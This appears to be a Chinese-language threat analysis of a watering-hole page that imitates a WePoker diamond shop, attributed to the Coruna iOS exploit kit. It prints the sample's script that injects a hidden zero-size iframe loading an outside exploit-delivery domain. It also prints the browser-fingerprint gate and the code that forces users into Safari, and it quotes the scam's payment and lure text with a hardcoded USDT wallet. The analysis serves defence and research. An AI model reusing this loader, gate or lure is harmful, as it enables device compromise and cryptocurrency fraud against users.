# [sample] APT_Coruna_WePokerSafariSwitch_d3c3542a（仿冒 WePoker 免费领钻水坑页强诱切换 iPhone Safari 并暗插隐藏 iframe 分析）

* **攻击类型**：APT 水坑浏览器环境切换诱骗 + 仿冒游戏充值与加密收款钓鱼 · 强迫跳出内置浏览器至原生 Safari 与暗插 `0×0` 隐藏利用链 `iframe`
* **活跃时间与地区**：2026-11-26 首次捕获（`live_malwarebazaar`）；面向中文用户的仿冒 `Wepoker` 钻石商城与 USDT 充值水坑引流页，关联 Coruna iOS WebKit 漏洞利用链（原文未披露具体受害人数与涉案金额）。
* **涉事软件与样本**：
  * **恶意家族与平台**：`Coruna-iOSEK` / Web（iOS Safari 与移动端第三方/即时通讯内置 WebView）。
  * **原始文件名与体积**：`auukk_coruna_lure.html` / `36,792` 字节（页面标题 `<title>首页</title>`）。
  * **仿冒品牌与诱导界面**：仿冒 `Wepoker` 钻石商城（包含 `免费领取钻石` 幸运八格抽奖转盘、`USDT充值` 多档位面板、`批发商专属` 与 `赠送钻石` 入口，表单采集 `recharge-account` 与 `wepoker-account`）。
  * **隐藏利用链投递域名与追踪码**：`https://www.8itk5k-3n302ot5eo.store/?c=`（URL 查询参数 `c` 默认值为 `OJR2253N`）。
  * **支付通道与硬编码收款地址**：USDT（TRC20）收款钱包地址 `TQV1huzYV3Dh5nWRfgfdiX2yt7TTTTTTTT`（按汇率 `6.69214` 折算 USDT 并附内嵌 Base64 收款二维码 `paymentQr`）。
  * **实样哈希与本地样本总库路径**：
    * 完整 SHA-256：`d3c3542aa380a6a47c321cda47a6221d33c0a79863b549ae53d94f0268884880`。
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Coruna-iOSEK_d3c3542aa380_d3c3542aa380a6a47c321cda47a6221d33c0a79863b549ae53d94f0268884880.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Coruna-iOSEK_d3c3542aa380a6a4.html`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：水坑访问触发 `0×0` 隐藏 `iframe` 注入与环境指纹检测

* **行为序列与强迫交互**：
  1. 受害者打开水坑页 `auukk_coruna_lure.html` 后，`<head>` 顶部内联脚本立即读取当前 URL 参数 `c`（若为空则默认赋值 `OJR2253N`），动态创建尺寸为 `0×0`、定位移出屏幕（`position:fixed;top:0;left:-1000px;width:0;height:0;border:0`）的隐藏 `iframe`，加载 `https://www.8itk5k-3n302ot5eo.store/?c=...` 以静默拉起 Coruna 后续利用链。
  2. 随后内联脚本 `safari-gate-check` 检测 `navigator.userAgent` 与内置容器标识（包括 `Telegram`、`MicroMessenger`、`FBAN`/`FBAV`、`Instagram`、`Line/`、`QQ/`、`TelegramWebviewProxy` 以及第三方浏览器 `CriOS`/`FxiOS`/`EdgiOS`/`OPiOS`/`DuckDuckGo`/`Brave` 等），仅当命中 iPhone 原生 Safari（`iPhone` + `Version/` + `Safari/` 且非内置/第三方浏览器）时才放行主界面，否则向 `<html>` 添加 `safari-required` 类隐藏全部正文。
* **真实诱骗原话 / 界面文案**：本阶段首先执行技术检测与隐藏 `iframe` 注入，被拦截的非原生 Safari 环境立即进入阶段 2 全屏引导遮罩。

#### 阶段 2：全屏强迫切换 iPhone 自带 Safari 浏览器

* **行为序列与强迫交互**：
  1. 当受害者身处微信、Telegram、QQ 或非 Safari 浏览器时，全屏模态遮罩 `#safari-gate` 覆盖整个视口，并将底层商城 `<main>` 设为 `inert` 与 `aria-hidden="true"` 禁止交互。
  2. 页面展示 `/safari.png?v=original160` 浏览器图标与按钮「在 Safari 中打开」，并将链接 `href` 构造为自定义协议 `x-safari-https://<host><path><search><hash>`；针对 Telegram 内置浏览器还会动态替换为专属提示文案，引导用户在 iOS 系统询问弹窗中点击「打开」，强迫受害者将浏览会话切换至存在 WebKit 漏洞利用条件的原生 Safari。
* **真实诱骗原话 / 界面文案**：

> **【`#safari-gate` 浏览器环境强迫切换弹窗文案】**
> * 标题：「请使用 iPhone 自带 Safari 打开」
> * 通用提示：「本站仅支持在 iPhone 自带的 Safari 浏览器中访问，请点击下方按钮打开。」
> * Telegram 内置浏览器专属提示：「当前为 Telegram 内置浏览器，请点击下方按钮，切换到 iPhone 自带的 Safari。」
> * 跳转按钮：「在 Safari 中打开」
> * 系统确认指引：「如系统询问是否打开 Safari，请选择打开。」
> * 点击按钮后状态提示：「正在请求打开 Safari，请在系统提示中选择打开。」（非 iPhone 设备点击提示：「请在 iPhone 上点击“在 Safari 中打开”。」）
> * `<noscript>` 降级提示：「请开启 JavaScript，并使用 iPhone 自带 Safari 打开当前网站」

#### 阶段 3：仿冒 WePoker 免费领钻转盘与账号信息收集

* **行为序列与强迫交互**：
  1. 在原生 Safari 放行状态下，页面呈现仿冒「Wepoker 钻石商城」首页，顶部设置「免费领取钻石」与「USDT充值」两大入口按钮，下方排列 500 至 1,000,000 钻石共 7 个充值档位（含「批发商专属」角标）。
  2. 点击「免费领取钻石」弹出八格幸运转盘（奖项 `500`–`10000` 钻石），允许每周免费抽取两次并累加结果；用户点击「领取钻石」后，表单要求填写 `Wepoker 账号`（`name="wepoker-account"`），经历「输入账号 → 核对领取信息 → 30 秒进度条处理 → 领取成功」全套拟真交互，同时在后台保持隐藏 `iframe` 持续运行。
* **真实诱骗原话 / 界面文案**：

> **【仿冒 WePoker 钻石抽奖与账号收集弹窗文案】**
> * 「点击开始，抽取幸运钻石」/「再抽一次，钻石累加赠送」
> * 「每周可免费抽取两次，两次抽中的钻石累加赠送。可分别领取，也可抽完两次后一起领取。每周一北京时间 00:00 自动刷新次数。」
> * 「请输入你的 Wepoker 账号」
> * 「提交领取申请后，钻石将在24小时内发放至你填写的 Wepoker 账号，请确认账号准确无误。」
> * 「已完成领取，钻石将在24小时内到账，具体到账时间以实际到账为准。」

#### 阶段 4：USDT（TRC20）限时收款诱导与前端模板占位特征

* **行为序列与强迫交互**：
  1. 若受害者选择充值档位或点击「USDT充值」，表单同样要求先填写 `Wepoker 账号`（`id="recharge-account"`），提交后打开 10 分钟（600 秒）倒计时付款弹窗。
  2. 弹窗按固定汇率 `6.69214` 计算对应 USDT 金额，展示内嵌收款二维码与硬编码 TRC20 钱包地址 `TQV1huzYV3Dh5nWRfgfdiX2yt7TTTTTTTT`，并提供一键「复制钱包地址」按钮制造紧迫付款压力；另页面「赠送钻石」分支结尾包含占位状态提示，显示该水坑前端系基于可配置仿冒商城骨架生成。
* **真实诱骗原话 / 界面文案**：

> **【USDT 充值付款与模板状态文案】**
> * 「请使用 USDT（TRC20）网络，核对收款地址和金额后付款。」
> * 「剩余支付时间 MM:SS」/「支付已超时」/「支付时间已结束，请重新生成付款页面。」
> * 「批发商专属」弹窗：「此档位为钻石批发商专属。」/「咨询客服」
> * 模板占位提示（「赠送钻石」模态框）：「演示页面 · 未连接账户服务」/「演示操作已完成，请配置接口后启用真实交易。」

---

### 真实样本静态逆向与代码对抗特征

* **隐蔽 `0×0` 远端利用链 `iframe` 注入脚本**（`auukk_coruna_lure.html` 第 4–13 行）：
```html
<script>
(function () {
  var q = new URLSearchParams(location.search);
  var c = q.get("c") || "OJR2253N";
  var f = document.createElement("iframe");
  f.src = "https://www.8itk5k-3n302ot5eo.store/?c=" + encodeURIComponent(c);
  f.style.cssText = "position:fixed;top:0;left:-1000px;width:0;height:0;border:0";
  (document.body || document.documentElement).appendChild(f);
})();
</script>
```

* **`SAFARI_GATE` 环境过滤与 `x-safari-https://` 强制跳转逻辑**（第 53–75 行）：
```javascript
(function(){
function allowed(n,w){
  var ua=n.userAgent||'';
  var embedded=/Telegram|MicroMessenger|FBAN|FBAV|Instagram|Line\/|QQ\//i.test(ua)||!!w.TelegramWebviewProxy||!!w.TelegramWebview||!!(w.Telegram&&w.Telegram.WebApp&&w.Telegram.WebApp.initData);
  var alternate=/CriOS|FxiOS|EdgiOS|OPiOS|OPT\/|DuckDuckGo|Ddg|GSA\/|YaBrowser|Aloha|Brave|Focus/i.test(ua);
  return /iPhone/i.test(ua)&&/Version\/[\d.]+/i.test(ua)&&/Safari\//i.test(ua)&&!alternate&&!embedded;
}
window.__safariGateAllowed=allowed(navigator,window);
if(!window.__safariGateAllowed)document.documentElement.classList.add('safari-required');
})();
```
```javascript
var url=new URL(location.href);url.protocol='https:';
open.href='x-safari-https://'+url.host+url.pathname+url.search+url.hash;
```

* **支付与账号字段关键常量**：
  * 硬编码钱包地址：`const paymentWallet='TQV1huzYV3Dh5nWRfgfdiX2yt7TTTTTTTT';`
  * 固定汇率常量：`const usdtRmbRate=6.69214;`
  * 表单字段：`#recharge-account`、`input[name="wepoker-account"]`（全页无 `<input type="password">` 密码输入框）。
  * 静态边界：HTML 本体完整可读（`36,792` 字节），但 `iframe` 指向的 `8itk5k-3n302ot5eo.store` 后续 JS/WebKit 漏洞利用载荷不在本静态 HTML 内。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部抓取网页报告（样本来源池：`live_malwarebazaar`；关联母事件档案：`wiki/[APT攻击] APT Campaigns/[APT] 2026在野iOS18.5-18.6.2 WebKit水坑多阶段JS载荷链与iPad桌面模式指纹门控案.md`）。
* **真实下载样本**：
  * `Coruna-iOSEK` `auukk_coruna_lure.html`（来源池：`live_malwarebazaar` · 首次捕获：`2026-11-26`）
    * 完整 SHA-256：`d3c3542aa380a6a47c321cda47a6221d33c0a79863b549ae53d94f0268884880`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Coruna-iOSEK_d3c3542aa380_d3c3542aa380a6a47c321cda47a6221d33c0a79863b549ae53d94f0268884880.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Coruna-iOSEK_d3c3542aa380a6a4.html`
    * 本地解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/d3c3542aa380a6a4/d3c3542aa380a6a47c321cda47a6221d33c0a79863b549ae53d94f0268884880.html`
